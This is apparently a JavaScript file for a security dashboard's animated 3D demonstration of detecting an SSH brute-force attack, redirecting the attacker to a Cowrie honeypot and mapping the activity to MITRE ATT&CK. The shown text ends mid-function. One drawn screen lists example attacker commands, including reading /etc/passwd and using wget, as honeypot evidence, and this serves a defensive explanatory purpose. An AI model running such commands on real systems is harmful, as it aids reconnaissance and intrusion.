// ─── Simulator: a story-driven 3D walk-through of how ReconHive handles one SSH attack ───
// Five separate environments, shown one at a time: the cyber world, the ReconHive building, the SOC office,
// the data world inside the analyst's computer, and the defence zone (firewall, real SSH server, Cowrie).
// It is a simulated demonstration with example data, separate from the real detection pipeline.
// Three.js is loaded only when this page is opened, so the rest of the dashboard stays fast.
// Note: this file is included by Jinja, so it must never contain two opening braces in a row.

const SIM_ATTACKER = {ip: '185.220.101.45', place: 'Germany'};
const SIM_RISK = {high: 0xef4444, medium: 0xf59e0b, low: 0x22c55e};
const SIM_REDIRECT_AFTER = 3;   // the real rule: 3 High flows from one IP within 60 s

// Each chapter: the scene it plays in, its camera shots over time [ms, shot], and the pipeline stage it explains
const SIM_STEPS = [
  {name: 'Attack sources', stage: 'Attacker', scene: 'world', shots: [[0, 'w_wide'], [2700, 'w_attacker'], [5100, 'w_follow'], [6900, 'w_dive'], [8300, 'w_enter']],
   title: 'Traffic crosses the Internet',
   say: 'Suspicious traffic is heading toward <b>ReconHive</b>.',
   text: 'An attacker brute-forces SSH; scanners and normal users connect too.',
   facts: [['Attacker', '185.220.101.45'], ['Others', 'scanners · users']], page: ['Attack map', 'monitor']},
  {name: 'Packet capture', stage: 'Packet capture', scene: 'building', shots: [[0, 'b_wide'], [2600, 'b_sensor'], [5400, 'b_door'], [7400, 'b_enter']],
   title: 'Every packet is captured at the door',
   say: 'Every packet is captured at the <b>network gate</b>.',
   text: 'Scapy captures every packet and groups them into flows.',
   facts: [['Host', 'AWS EC2'], ['Output', 'one flow per connection']], page: ['Live Monitor', 'monitor']},
  {name: 'SOC alert', stage: 'Alert appears', scene: 'office', shots: [[0, 'o_enter'], [2400, 'o_desk'], [4000, 'o_alert'], [6400, 'o_monitor']],
   title: 'An alert reaches the analyst',
   say: 'All quiet… until a <b>HIGH RISK</b> alert appears.',
   text: 'A High flow raises an alert on the dashboard and by email.',
   facts: [['Alert', 'High · Brute Force'], ['Port', '22']], page: ['Alerts', 'alerts']},
  {name: 'Flow features', stage: 'Flow features', scene: 'data', shots: [[0, 'd_portal'], [2200, 'd_capture'], [5000, 'd_features']],
   title: 'Flows become numbers',
   say: 'Packets become flows, flows become <b>21 features</b>.',
   text: 'Each flow becomes 21 features, as in CIC-IDS2017.',
   facts: [['Features', '21'], ['Example', 'duration, bytes/s']], page: ['ML Classifier', 'classifier']},
  {name: 'Random Forest', stage: 'ML + risk decision', scene: 'data', shots: [[0, 'd_core'], [4600, 'd_lanes']],
   title: 'The forest votes',
   say: '<b>100 trees</b> vote: <b>92 / 100 → High</b>.',
   text: 'Model 1 rates the risk; model 2 names the attack.',
   facts: [['Risk model', '92 → High'], ['Attack-type model', 'Brute Force']], page: ['Explainable ML', 'xai']},
  {name: 'Firewall redirect', stage: 'Mitigation', scene: 'defence', shots: [[0, 'f_wide'], [2600, 'f_gate']],
   title: 'Redirect only when the rule is met',
   say: 'After <b>3 High flows in 60 s</b>, the gate turns.',
   text: 'After 3 High flows in 60 s, only this IP is redirected to Cowrie.',
   // the other two real rules (monitor.py RedirectRule): not animated in this one-attacker story, but listed
   facts: [['Rule', '3 High / 60 s'], ['Also', '5 High / 60 min (slow) · 20 Medium / 10 min (scan)'], ['Action', '22 → 2222']], page: ['IP Manager', 'ipmgr']},
  {name: 'Cowrie honeypot', stage: 'Cowrie', scene: 'defence', shots: [[0, 'f_cowrie'], [3000, 'f_term']],
   title: 'The attacker enters a decoy',
   say: 'The attacker is now inside <b>Cowrie</b>. Every command is recorded.',
   text: 'Cowrie is a decoy: logins and commands are recorded, nothing runs.',
   facts: [['Prompt', 'root@svr04:~#'], ['Real server', 'untouched']], page: ['Honeypot', 'honeypot']},
  {name: 'Investigation', stage: 'Alerts & reports', scene: 'office', shots: [[0, 'o_desk'], [3200, 'o_review'], [6000, 'o_face']],
   title: 'Mission complete',
   say: 'Risk, redirect, commands and <b>MITRE ATT&amp;CK</b>: all in one place.',
   text: 'The Attacker Profile joins the detection, redirect, session and MITRE mapping.',
   facts: [['MITRE', 'T1110 · T1059.004'], ['Action', 'redirected 22 → 2222']], page: ['Attacker Profile', 'profile']},
];
const SIM_STEP_MS = 9000;
const SIM = {three: null, built: false, step: 0, playing: true, stepStart: 0, pausedAt: 0, overview: false, raf: 0, last: 0};

// ─── sound effects: synthesized with Web Audio (no files); on/off saved in this browser ───
const SFX = {ctx: null, on: store.get('simSound', true), last: {}};
const SIM_SFX_KEEP = ['whoosh', 'attack', 'capture', 'lane', 'type', 'alarm', 'score', 'lock', 'success'];   // new place · office typing · alert · model verdict · rule met · mission complete
function simSfx(name) {
  if (!SFX.on || SIM.prewarm || S.page !== 'simulator' || !SIM_SFX_KEEP.includes(name)) return;   // only the key story moments, so it never sounds cluttered
  if (!simAudioReady() && navigator.userActivation && !navigator.userActivation.hasBeenActive) { simSoundHint(); return; }   // still blocked: wait for the first click
  const now = performance.now(); if (now - (SFX.last[name] || 0) < ({blip: 140, key: 60, type: 55, gate: 200, attack: 450, enter: 320, capture: 380, lane: 300}[name] || 250)) return; SFX.last[name] = now;   // no machine-gun repeats
  try {
    SFX.ctx ||= new (window.AudioContext || window.webkitAudioContext)();
    const ac = SFX.ctx; if (ac.state === 'suspended') ac.resume();
    const t0 = ac.currentTime, out = ac.createGain(); out.gain.value = 0.28; out.connect(ac.destination);
    const tone = (f, at, dur, type = 'sine', vol = 1, f2) => {   // one note with a quick fade
      const o = ac.createOscillator(), g = ac.createGain(); o.type = type; o.frequency.setValueAtTime(f, t0 + at);
      if (f2) o.frequency.exponentialRampToValueAtTime(f2, t0 + at + dur);
      g.gain.setValueAtTime(0.0001, t0 + at); g.gain.exponentialRampToValueAtTime(vol, t0 + at + 0.015); g.gain.exponentialRampToValueAtTime(0.0001, t0 + at + dur);
      o.connect(g); g.connect(out); o.start(t0 + at); o.stop(t0 + at + dur + 0.02);
    };
    const pluck = (f, at, vol) => { tone(f, at, 0.28, 'sine', vol); tone(f * 2.01, at, 0.12, 'sine', vol * 0.25); };   // soft marimba-like note
    const noise = (at, dur, vol, from, to) => {   // filtered noise sweep = whoosh
      const b = ac.createBuffer(1, ac.sampleRate * dur, ac.sampleRate), d = b.getChannelData(0); for (let i = 0; i < d.length; i++) d[i] = Math.random() * 2 - 1;
      const src = ac.createBufferSource(), f = ac.createBiquadFilter(), g = ac.createGain(); src.buffer = b; f.type = 'bandpass'; f.Q.value = 1.2;
      f.frequency.setValueAtTime(from, t0 + at); f.frequency.exponentialRampToValueAtTime(to, t0 + at + dur);
      g.gain.setValueAtTime(0.0001, t0 + at); g.gain.linearRampToValueAtTime(vol, t0 + at + dur * 0.4); g.gain.linearRampToValueAtTime(0.0001, t0 + at + dur);
      src.connect(f); f.connect(g); g.connect(out); src.start(t0 + at);
    };
    ({
      whoosh: () => noise(0, 0.7, 0.5, 250, 1600),                                        // moving to a new place
      chapter: () => { tone(660, 0, 0.12, 'sine', 0.5); tone(990, 0.08, 0.18, 'sine', 0.4); },
      alarm: () => [0, 0.32, 0.64].forEach(a => { tone(880, a, 0.14, 'square', 0.35); tone(660, a + 0.15, 0.14, 'square', 0.35); }),
      score: () => { tone(520, 0, 0.1, 'triangle', 0.6); tone(390, 0.1, 0.25, 'triangle', 0.6); },   // model verdict: High
      lock: () => { tone(330, 0, 0.18, 'triangle', 0.45); tone(495, 0.14, 0.3, 'triangle', 0.45); },   // firewall rule switches
      key: () => tone(1800 + Math.random() * 400, 0, 0.03, 'square', 0.12),
      blip: () => tone(1200, 0, 0.05, 'sine', 0.15),
      success: () => [523, 659, 784, 1047].forEach((f, i) => tone(f, i * 0.11, 0.35, 'triangle', 0.5)),
      swish: () => noise(0, 0.35, 0.35, 900, 3200),                                           // camera move
      ping: () => { tone(1320, 0, 0.25, 'sine', 0.25); tone(1980, 0.06, 0.3, 'sine', 0.12); },   // radar / beacon
      door: () => { noise(0, 0.5, 0.5, 200, 900); tone(320, 0.05, 0.3, 'sine', 0.25, 480); },     // glass doors slide open
      gate: () => tone(220, 0, 0.18, 'square', 0.18, 160),                                    // packet through the firewall
      attack: () => { tone(1400, 0, 0.16, 'sawtooth', 0.22, 260); tone(90, 0.02, 0.12, 'square', 0.12, 60); },   // short laser zap + thump
      enter: () => { noise(0, 0.22, 0.35, 400, 2600); tone(520, 0.18, 0.09, 'sine', 0.35, 1040); },   // quick whoosh, then a soft pop as the packet goes into a machine
      capture: () => { tone(740, 0, 0.07, 'sine', 0.3, 1110); tone(1480, 0.06, 0.1, 'sine', 0.18); },   // soft scanner "bip" as data enters the sensor
      lane: () => pluck(880, 0, 0.2),   // one soft "ding" for any packet, whatever its risk (the colour shows the level)
      threat: () => { tone(110, 0, 1.6, 'sawtooth', 0.35, 220); tone(55, 0, 1.6, 'sine', 0.5); [0.15, 0.6, 1.05].forEach(a => { tone(740, a, 0.22, 'square', 0.18, 520); }); noise(1.1, 0.8, 0.4, 2400, 300); },   // ~2 s: rising rumble + three warning blips, ends with a whoosh
      type: () => tone(2200 + Math.random() * 600, 0, 0.02, 'square', 0.08),                  // keyboard
    })[name]();
  } catch (e) { /* audio not available: stay silent */ }
}
// Background hum per place (quiet, continuous): bright in the world, calm in the office, deep in the data world
const SIM_HUM = {world: [110, 0.05], building: [98, 0.045], office: [82, 0.04], data: [55, 0.07], defence: [73, 0.055]};
function simAmbient() {}   // no background sound: only short effects at key moments
function simSoundBtn() {
  const b = $('sim-sound'), wait = SFX.on && !simAudioReady();
  b.innerHTML = SFX.on && !wait ? '&#128266;' : '&#128263;';
  b.title = !SFX.on ? 'Sound off · click to turn on' : wait ? 'Sound is blocked by the browser · click anywhere to turn it on' : 'Sound on · click to turn off';
  b.setAttribute('aria-pressed', String(SFX.on && !wait)); b.classList.toggle('wait', wait);
}
$('sim-sound').onclick = () => {
  if (performance.now() - (SFX.unlockedAt || 0) < 800) { simSoundBtn(); return; }   // this click only unlocked the audio: keep sound on
  SFX.on = !SFX.on; store.set('simSound', SFX.on); simSoundBtn(); if (SFX.on) simSfx('chapter');
};
simSoundBtn();
// Browsers block sound until the first click / key on the page (e.g. after a reload).
// Every gesture checks the audio: the first one switches it on and plays a chime; the hint disappears.
function simAudioReady() { return !!SFX.ctx && SFX.ctx.state === 'running'; }
function simSoundHint() { simSoundBtn(); }   // the button shows the state; no separate hint
['pointerdown', 'keydown', 'touchend'].forEach(ev => document.addEventListener(ev, () => {
  if (!SFX.on || simAudioReady()) return;
  SFX.unlockedAt = performance.now();
  try {
    SFX.ctx ||= new (window.AudioContext || window.webkitAudioContext)();
    SFX.ctx.resume().then(() => { simSoundHint(); if (S.page === 'simulator') { SFX.last = {}; simSfx('chapter'); } });
  } catch (e) {}
}, true));
setInterval(simSoundHint, 1000);

function simLoadThree() {
  if (window.THREE) return Promise.resolve();
  return SIM.three || (SIM.three = new Promise((ok, fail) => {
    const s = document.createElement('script');
    s.src = 'https://cdnjs.cloudflare.com/ajax/libs/three.js/r128/three.min.js';
    s.onload = ok; s.onerror = () => { SIM.three = null; fail(new Error('3D library could not be loaded')); };
    document.head.append(s);
  }));
}

loaders.simulator = async (bg) => {
  if (bg) return;   // nothing to poll: the story is scripted
  simRenderSteps();
  try { await simLoadThree(); } catch (e) { $('sim-loading').textContent = e.message + ' (check the internet connection).'; return; }
  if (!SIM.built && !SIM.building) {
    SIM.building = true;
    try { simBuild(); } catch (e) { SIM.building = false; $('sim-loading').textContent = '3D scene failed: ' + e.message; console.error(e); return; }
  }
  if (!SIM.built) return;
  $('sim-loading').hidden = true;
  simResize();
  simLoop();
};

// ─── right column ───
function simRenderSteps() {
  $('sim-steps').innerHTML = SIM_STEPS.map((s, i) => `<li data-i="${i}" class="${i === SIM.step ? 'on' : i < SIM.step ? 'done' : ''}">
    <span class="n">${i < SIM.step ? '&#10003;' : i + 1}</span><span class="nm">${esc(s.name)}</span><span class="st">${esc(s.stage)}</span><span class="bar"></span></li>`).join('');
  const s = SIM_STEPS[SIM.step];
  $('sim-count').textContent = (SIM.step + 1) + ' / ' + SIM_STEPS.length;
  // one tidy line: title + sentence on the left, key facts as small chips, link on the right
  $('sim-detail').innerHTML = `<div class="sd-text"><b>${esc(s.title)}</b><span>${esc(s.text)}</span></div>
    <div class="sd-facts">${s.facts.map(([k, v]) => `<span class="sd-chip"><i>${esc(k)}</i>${esc(v)}</span>`).join('')}</div>
    <button type="button" class="sd-go" data-go="${s.page[1]}">${esc(s.page[0])} &#8250;</button>`;
}
$('sim-steps').onclick = e => { const li = e.target.closest('li'); if (li) simGo(+li.dataset.i); };
$('sim-detail').onclick = e => { const b = e.target.closest('[data-go]'); if (b) goTo(b.dataset.go); };
$('sim-prev').onclick = () => simGo(Math.max(0, SIM.step - 1));
$('sim-next').onclick = () => simGo(Math.min(SIM_STEPS.length - 1, SIM.step + 1));
$('sim-restart').onclick = () => { SIM.playing = true; simGo(0); };
$('sim-play').onclick = () => {
  if (!SIM.playing && SIM.step === SIM_STEPS.length - 1 && SIM.pausedAt >= SIM_STEP_MS) { SIM.playing = true; simGo(0); return; }
  SIM.playing = !SIM.playing; simPlayLabel();
};
$('sim-overview').onclick = () => { SIM.overview = !SIM.overview; $('sim-overview').setAttribute('aria-pressed', String(SIM.overview)); };
$('sim-free').onclick = () => { if (!SIM.free) return; if (SIM.free.on) simFreeOff(); else simFreeOn(); };
// Full screen: the 3D stage (with its title, legend and controls) fills the screen; Esc or the button exits.
// The ResizeObserver on the stage resizes the 3D view automatically.
const simFullEl = () => document.fullscreenElement || document.webkitFullscreenElement;
$('sim-full').onclick = () => {
  const stage = $('sim-stage');
  if (simFullEl()) (document.exitFullscreen || document.webkitExitFullscreen).call(document);
  else (stage.requestFullscreen || stage.webkitRequestFullscreen).call(stage);
};
['fullscreenchange', 'webkitfullscreenchange'].forEach(ev => document.addEventListener(ev, () => {
  const on = simFullEl() === $('sim-stage'), b = $('sim-full');
  b.setAttribute('aria-pressed', String(on)); b.title = on ? 'Exit full screen (Esc)' : 'Full screen'; b.setAttribute('aria-label', b.title);
}));
function simPlayLabel() { const t = SIM.playing ? 'Pause' : (SIM.step === SIM_STEPS.length - 1 && SIM.pausedAt >= SIM_STEP_MS ? 'Replay' : 'Play'), b = $('sim-play');
  b.innerHTML = SIM.playing ? '&#10074;&#10074;' : t === 'Replay' ? '&#8634;' : '&#9654;'; b.title = t; b.setAttribute('aria-label', t); }
function simGo(i) {
  SIM.step = i; SIM.stepStart = performance.now(); SIM.pausedAt = 0; SIM.typed = 0;
  SIM.overview = false; $('sim-overview').setAttribute('aria-pressed', 'false');
  if (SIM.free && SIM.free.on) simFreeOff();   // a new chapter goes back to the guided camera
  simRenderSteps(); simPlayLabel();
  if (SIM.built) simOnStep();
}

// ─── building blocks ───
function simMat(color, glow) {
  const key = color + (glow ? 'g' : '');
  if (!SIM.mats.has(key)) SIM.mats.set(key, new SIM.T.MeshStandardMaterial(glow ? {color, emissive: color, emissiveIntensity: 0.7, roughness: 0.5} : {color, roughness: 0.65, metalness: 0.05}));
  return SIM.mats.get(key);
}
function simRoundBox(w, h, d, r) {   // box with bevelled edges: corner vertices pulled onto a small rounded edge
  const T = SIM.T, g = new T.BoxGeometry(w, h, d, 3, 3, 3), pos = g.attributes.position, v = new T.Vector3(), c = new T.Vector3(), lim = [w / 2 - r, h / 2 - r, d / 2 - r];
  for (let i = 0; i < pos.count; i++) {
    v.fromBufferAttribute(pos, i);
    c.set(Math.max(-lim[0], Math.min(lim[0], v.x)), Math.max(-lim[1], Math.min(lim[1], v.y)), Math.max(-lim[2], Math.min(lim[2], v.z)));
    const n = v.clone().sub(c); if (n.lengthSq() > 1e-9) v.copy(c).add(n.setLength(r));
    pos.setXYZ(i, v.x, v.y, v.z);
  }
  g.computeVertexNormals();
  return g;
}
function simBox(w, h, d, color, x, y, z, parent, o = {}) {
  const m = Math.min(w, h, d), r = o.r ?? (m < 0.12 || Math.max(w, h, d) > 30 ? 0 : Math.min(0.12, m * 0.18)), key = w + ',' + h + ',' + d + ',' + r;
  if (!SIM.geos.has(key)) SIM.geos.set(key, r ? simRoundBox(w, h, d, r) : new SIM.T.BoxGeometry(w, h, d));
  return simAdd(new SIM.T.Mesh(SIM.geos.get(key), o.mat || simMat(color, o.glow)), x, y, z, parent, o);
}
function simAdd(m, x, y, z, parent, o = {}) {
  m.position.set(x, y, z); m.castShadow = !o.glow && !o.noShadow; m.receiveShadow = true;
  parent.add(m);
  return m;
}
const simCyl = (rt, rb, h, color, x, y, z, parent, seg = 16, o) => simAdd(new SIM.T.Mesh(new SIM.T.CylinderGeometry(rt, rb, h, seg), simMat(color, o && o.glow)), x, y, z, parent, o);
const simBall = (r, color, x, y, z, parent, o) => simAdd(new SIM.T.Mesh(new SIM.T.SphereGeometry(r, 18, 12), simMat(color, o && o.glow)), x, y, z, parent, o);
const simV = (x, y, z) => new SIM.T.Vector3(x, y, z);
function simGroup(parent, x = 0, y = 0, z = 0, ry = 0) { const g = new SIM.T.Group(); g.position.set(x, y, z); g.rotation.y = ry; parent.add(g); return g; }
function simTree(parent, x, z, s = 1, y = 0) {   // blocky tree
  const g = simGroup(parent, x, y, z); g.scale.setScalar(s);
  simBox(0.3, 0.9, 0.3, 0x8b5a2b, 0, 0.45, 0, g);
  simBox(1.2, 0.8, 1.2, 0x2f9e44, 0, 1.25, 0, g); simBox(0.8, 0.5, 0.8, 0x40c057, 0, 1.85, 0, g);
  return g;
}
function simCloud(parent, x, y, z, s = 1) {
  const g = simGroup(parent, x, y, z); g.scale.setScalar(s);
  [[0, 0, 0, 1.6, 0.8, 1.2], [1.1, -0.15, 0.2, 1.2, 0.6, 1], [-1.0, -0.2, 0, 1.1, 0.55, 0.9], [0.3, 0.45, 0, 1.0, 0.5, 0.8]].forEach(([a, b, c, w, h, d]) => simBox(w, h, d, 0xffffff, a, b, c, g, {noShadow: true}));
  return g;
}
function simCanvas(w, h) { const c = document.createElement('canvas'); c.width = w; c.height = h; const tex = new SIM.T.CanvasTexture(c); tex.anisotropy = 4; return {c, x: c.getContext('2d'), tex, key: ''}; }
function simScreenMesh(screen, w, h, parent, x, y, z, ry = 0) {   // monitor: dark frame + glowing screen
  const g = simGroup(parent, x, y, z, ry);
  simBox(w + 0.1, h + 0.1, 0.06, 0x111827, 0, 0, -0.04, g);
  const m = new SIM.T.Mesh(new SIM.T.PlaneGeometry(w, h), new SIM.T.MeshBasicMaterial({map: screen.tex})); m.position.z = 0.001; g.add(m);
  return g;
}
function simSign(text, w, h, bg, fg, parent, x, y, z, ry = 0, font = 600) {   // flat sign with painted text
  const s = simCanvas(Math.round(w * 128), Math.round(h * 128)), {c, x: k} = s;
  if (bg !== 'transparent') { k.fillStyle = bg; k.fillRect(0, 0, c.width, c.height); }
  k.fillStyle = fg; k.font = `${font} ${Math.round(c.height * 0.55)}px Poppins, sans-serif`; k.textAlign = 'center'; k.textBaseline = 'middle'; k.fillText(text, c.width / 2, c.height / 2 + 2);
  const m = new SIM.T.Mesh(new SIM.T.PlaneGeometry(w, h), new SIM.T.MeshBasicMaterial({map: s.tex, transparent: bg === 'transparent'}));
  m.position.set(x, y, z); m.rotation.y = ry; parent.add(m);
  return m;
}
function simTag(title, color, parent, x, y, z) {   // small name tag that faces the camera
  const c = document.createElement('canvas'), k = c.getContext('2d'), tf = '600 34px Poppins, sans-serif';
  k.font = tf; const w = Math.ceil(k.measureText(title).width) + 46, h = 58;
  c.width = w; c.height = h;
  k.fillStyle = 'rgba(15,23,42,.16)'; k.fillRect(3, 4, w - 3, h - 4);
  k.fillStyle = '#ffffff'; k.fillRect(0, 0, w - 3, h - 4);
  k.fillStyle = '#' + color.toString(16).padStart(6, '0'); k.fillRect(0, 0, 8, h - 4);
  k.fillStyle = '#0F172A'; k.font = tf; k.textBaseline = 'top'; k.fillText(title, 24, 10);
  const tex = new SIM.T.CanvasTexture(c); tex.anisotropy = 4;
  const s = new SIM.T.Sprite(new SIM.T.SpriteMaterial({map: tex, depthTest: false, transparent: true}));
  s.position.set(x, y, z); s.scale.set(w / 150, h / 150, 1); s.renderOrder = 10; parent.add(s);
  return s;
}
// Stylised chibi character (big rounded head, small body); head, arms and legs on pivots so they can move
function simChar(parent, o) {
  const root = simGroup(parent), body = simGroup(root), skin = o.skin || 0xf6cfb0;
  const head = simGroup(body, 0, 1.62, 0);
  simBox(0.62, 0.6, 0.58, skin, 0, 0, 0, head, {r: 0.16});
  [-0.13, 0.13].forEach(x => {
    const eye = simBall(0.065, 0x1f2937, x, -0.01, 0.275, head); eye.scale.set(0.85, 1.15, 0.5);   // big oval eyes
    simBall(0.022, 0xffffff, x + 0.02, 0.03, 0.31, head); simBall(0.011, 0xffffff, x - 0.022, -0.035, 0.305, head);   // shine
    const blush = simBall(0.05, 0xfda4af, x * 1.75, -0.11, 0.265, head); blush.scale.set(1.2, 0.6, 0.3);
    if (o.lashes) { const l = simBox(0.05, 0.016, 0.02, 0x1f2937, x + Math.sign(x) * 0.07, 0.07, 0.29, head, {r: 0}); l.rotation.z = Math.sign(x) * 0.5; }
  });
  const smile = simAdd(new SIM.T.Mesh(new SIM.T.TorusGeometry(0.045, 0.011, 6, 16, Math.PI), simMat(0x9f1239)), 0, -0.13, 0.29, head, {noShadow: true}); smile.rotation.z = Math.PI;
  if (o.hood) { simBox(0.7, 0.24, 0.66, o.top, 0, 0.3, -0.02, head, {r: 0.1}); simBox(0.7, 0.6, 0.14, o.top, 0, 0.02, -0.32, head, {r: 0.06}); [-0.34, 0.34].forEach(x => simBox(0.08, 0.6, 0.6, o.top, x, 0.02, -0.02, head, {r: 0.03})); }
  else {
    simBox(0.68, 0.22, 0.64, o.hair, 0, 0.3, -0.02, head, {r: 0.1}); simBox(0.68, 0.5, 0.14, o.hair, 0, 0.06, -0.31, head, {r: 0.06});
    simBox(0.6, 0.1, 0.08, o.hair, 0, 0.21, 0.28, head, {r: 0.04});   // fringe
    if (o.longHair) { simBox(0.64, 0.8, 0.15, o.hair, 0, -0.38, -0.32, head, {r: 0.07}); [-0.33, 0.33].forEach(x => simBox(0.09, 0.62, 0.42, o.hair, x, -0.12, -0.08, head, {r: 0.04})); }
  }
  simBox(0.5, 0.56, 0.32, o.top, 0, 1.02, 0, body, {r: 0.1});
  if (o.badge) { simBox(0.14, 0.32, 0.02, 0xf8fafc, 0, 1.08, 0.165, body, {r: 0}); simBox(0.09, 0.06, 0.02, 0xffffff, 0.14, 1.0, 0.17, body, {r: 0}); }
  if (o.skirt) simBox(0.56, 0.26, 0.38, o.top, 0, 0.68, 0, body, {r: 0.08});
  const limb = (x, y, w, h, c, end) => { const p = simGroup(body, x, y, 0); simBox(w, h, w + 0.02, c, 0, -h / 2, 0, p, {r: w * 0.35}); simBox(w + 0.02, 0.13, w + 0.08, end, 0, -h + 0.04, 0.02, p, {r: 0.05}); return p; };
  const armL = limb(-0.33, 1.24, 0.15, 0.5, o.top, skin), armR = limb(0.33, 1.24, 0.15, 0.5, o.top, skin);
  const legC = o.skirt ? skin : o.bottom, legL = limb(-0.12, 0.72, 0.18, 0.66, legC, 0x334155), legR = limb(0.12, 0.72, 0.18, 0.66, legC, 0x334155);
  if (o.sit) { legL.rotation.x = legR.rotation.x = -1.5; armL.rotation.x = armR.rotation.x = -1.15; }
  root.scale.setScalar(o.scale || 1);
  return {root, body, head, armL, armR, legL, legR};
}
function simChair(parent, x, z, ry = 0, color = 0x1e3a5f) {
  const g = simGroup(parent, x, 0, z, ry);
  simCyl(0.05, 0.05, 0.5, 0x475569, 0, 0.27, 0, g, 8); simBox(0.6, 0.06, 0.6, 0x334155, 0, 0.04, 0, g);
  simBox(0.66, 0.1, 0.66, color, 0, 0.57, 0, g); simBox(0.66, 0.75, 0.1, color, 0, 0.98, 0.32, g);
  return g;
}
function simDesk(parent, x, z, w = 2.4, d = 1.1, ry = 0, color = 0xf1f5f9) {
  const g = simGroup(parent, x, 0, z, ry);
  simBox(w, 0.08, d, color, 0, 0.8, 0, g);
  [-1, 1].forEach(s => simBox(0.07, 0.8, d - 0.1, 0x94a3b8, s * (w / 2 - 0.08), 0.4, 0, g));
  return g;
}
// A mover: a mesh that follows a list of points (the list may grow, e.g. at the firewall)
function simMover(scene, pts, mesh, speed, opts = {}) { const p = {pts, mesh, speed, seg: 0, t: 0, ...opts}; mesh.position.copy(pts[0]); SIM.scenes[scene].movers.push(p); return p; }
function simStepMover(p, dt) {
  const a = p.pts[p.seg], b = p.pts[p.seg + 1];
  if (!b) return false;
  p.t += dt * p.speed / Math.max(0.05, a.distanceTo(b));
  if (p.t >= 1) { p.seg++; p.t = 0; p.onPoint && p.onPoint(p, p.seg); return true; }
  p.mesh.position.lerpVectors(a, b, p.t);
  return true;
}
function simPacketMesh(parent, color = 0xffffff, size = 0.22) {
  return simAdd(new SIM.T.Mesh(new SIM.T.BoxGeometry(size, size, size), new SIM.T.MeshStandardMaterial({color, emissive: color, emissiveIntensity: 0.5})), 0, 0, 0, parent, {noShadow: true});
}
function simColour(p, risk) { const c = SIM_RISK[risk]; p.mesh.material.color.setHex(c); p.mesh.material.emissive.setHex(c); }
function simArcPts(a, b, h) { return new SIM.T.QuadraticBezierCurve3(a, a.clone().lerp(b, 0.5).setY(h), b).getPoints(36); }
function simDashed(parent, pts, color) {
  const line = new SIM.T.Line(new SIM.T.BufferGeometry().setFromPoints(pts), new SIM.T.LineDashedMaterial({color, dashSize: 0.4, gapSize: 0.25, transparent: true, opacity: 0.85}));
  line.computeLineDistances(); parent.add(line); return line;
}
function simDropMover(p) { p.mesh.parent && p.mesh.parent.remove(p.mesh); p.mesh.geometry.dispose(); p.mesh.material.dispose(); }

// ─── ReconHive-style screens (dashboard, alert detail, Cowrie terminal) ───
function simDash(s, mode) {   // mode: normal | alert | investigate
  if (s.key === mode) return; s.key = mode;
  const {c, x} = s, W = c.width, u = W / 640, F = (wt, px) => `${wt} ${px * u}px Poppins, sans-serif`;
  x.fillStyle = '#0B1220'; x.fillRect(0, 0, W, c.height);
  x.fillStyle = '#111D35'; x.fillRect(0, 0, W, 44 * u);
  x.fillStyle = '#1E88D9'; x.beginPath(); x.arc(24 * u, 22 * u, 9 * u, 0, 7); x.fill();
  x.textBaseline = 'middle'; x.fillStyle = '#E2E8F0'; x.font = F(600, 18); x.fillText('ReconHive', 42 * u, 22 * u);
  x.fillStyle = '#94A3B8'; x.font = F(400, 13); x.fillText(mode === 'investigate' ? 'Attacker Profile · 185.220.101.45' : 'Live Monitor', 150 * u, 22 * u);
  [['Flows', '1,284', '#7CC4FA'], ['High', mode === 'normal' ? '13' : '14', '#F87171'], ['Medium', '26', '#FBBF24'], ['Redirected', mode === 'investigate' ? '1' : '0', '#4ADE80']].forEach(([l, v, col], i) => {
    const X = (12 + i * 156) * u, Y = 54 * u; x.fillStyle = '#14213A'; x.fillRect(X, Y, 146 * u, 60 * u);
    x.fillStyle = '#94A3B8'; x.font = F(400, 12); x.fillText(l, X + 10 * u, Y + 16 * u);
    x.fillStyle = col; x.font = F(600, 24); x.fillText(v, X + 10 * u, Y + 40 * u);
  });
  if (mode === 'investigate') {
    [['Risk level', 'HIGH · 92 / 100', '#F87171'], ['Attack type', 'Brute Force (ML)', '#E2E8F0'], ['Mitigation', 'Redirected 22 → 2222', '#4ADE80'],
     ['Honeypot', '6 logins · 11 commands', '#FBBF24'], ['Commands', 'uname -a · cat /etc/passwd · wget', '#E2E8F0'], ['MITRE ATT&CK', 'T1110 · T1059.004 · T1082', '#93C5FD']].forEach(([k, v, col], i) => {
      const Y = (132 + i * 34) * u; x.fillStyle = i % 2 ? '#0F1A2E' : '#111D35'; x.fillRect(12 * u, Y - 15 * u, 616 * u, 30 * u);
      x.fillStyle = '#94A3B8'; x.font = F(400, 14); x.fillText(k, 24 * u, Y); x.fillStyle = col; x.font = F(600, 15); x.fillText(v, 210 * u, Y);
    });
    x.fillStyle = '#14532D'; x.fillRect(12 * u, 342 * u, 616 * u, 30 * u); x.fillStyle = '#BBF7D0'; x.font = F(600, 14); x.fillText('Alert sent · evidence recorded · report ready', 24 * u, 357 * u);
  } else {
    x.fillStyle = '#94A3B8'; x.font = F(400, 12); x.fillText('Network flow activity', 14 * u, 132 * u);
    for (let i = 0; i < 26; i++) {   // flow chart: a fixed shape; High spikes at the end once the attack is detected
      const hl = 22 + ((i * 37) % 23), hh = mode !== 'normal' && i > 17 ? 30 + (i % 4) * 12 : (i % 7 === 3 ? 10 : 0);
      x.fillStyle = '#1E88D9'; x.fillRect((16 + i * 23.5) * u, (300 - hl) * u, 16 * u, hl * u);
      if (hh) { x.fillStyle = '#EF4444'; x.fillRect((16 + i * 23.5) * u, (300 - hl - hh) * u, 16 * u, hh * u); }
    }
    if (mode === 'alert' || mode === 'prompt') {
      x.fillStyle = '#7F1D1D'; x.fillRect(12 * u, 318 * u, 616 * u, 50 * u); x.fillStyle = '#EF4444'; x.fillRect(12 * u, 318 * u, 6 * u, 50 * u);
      x.fillStyle = '#FECACA'; x.font = F(700, 17); x.fillText('HIGH RISK DETECTED  ·  Brute Force  ·  port 22  ·  185.220.101.45', 28 * u, 343 * u);
    } else { x.fillStyle = '#64748B'; x.font = F(400, 14); x.fillText('No new High-risk alerts', 18 * u, 343 * u); }
    if (mode === 'prompt') {   // the analyst opens the alert: an "Investigate threat" action on the main screen
      x.fillStyle = 'rgba(5,8,15,.72)'; x.fillRect(0, 44 * u, W, 260 * u);
      x.fillStyle = '#EF4444'; x.fillRect(170 * u, 120 * u, 300 * u, 64 * u);
      x.fillStyle = '#FFFFFF'; x.font = F(700, 22); x.textAlign = 'center'; x.fillText('Investigate threat  ▶', 320 * u, 152 * u);
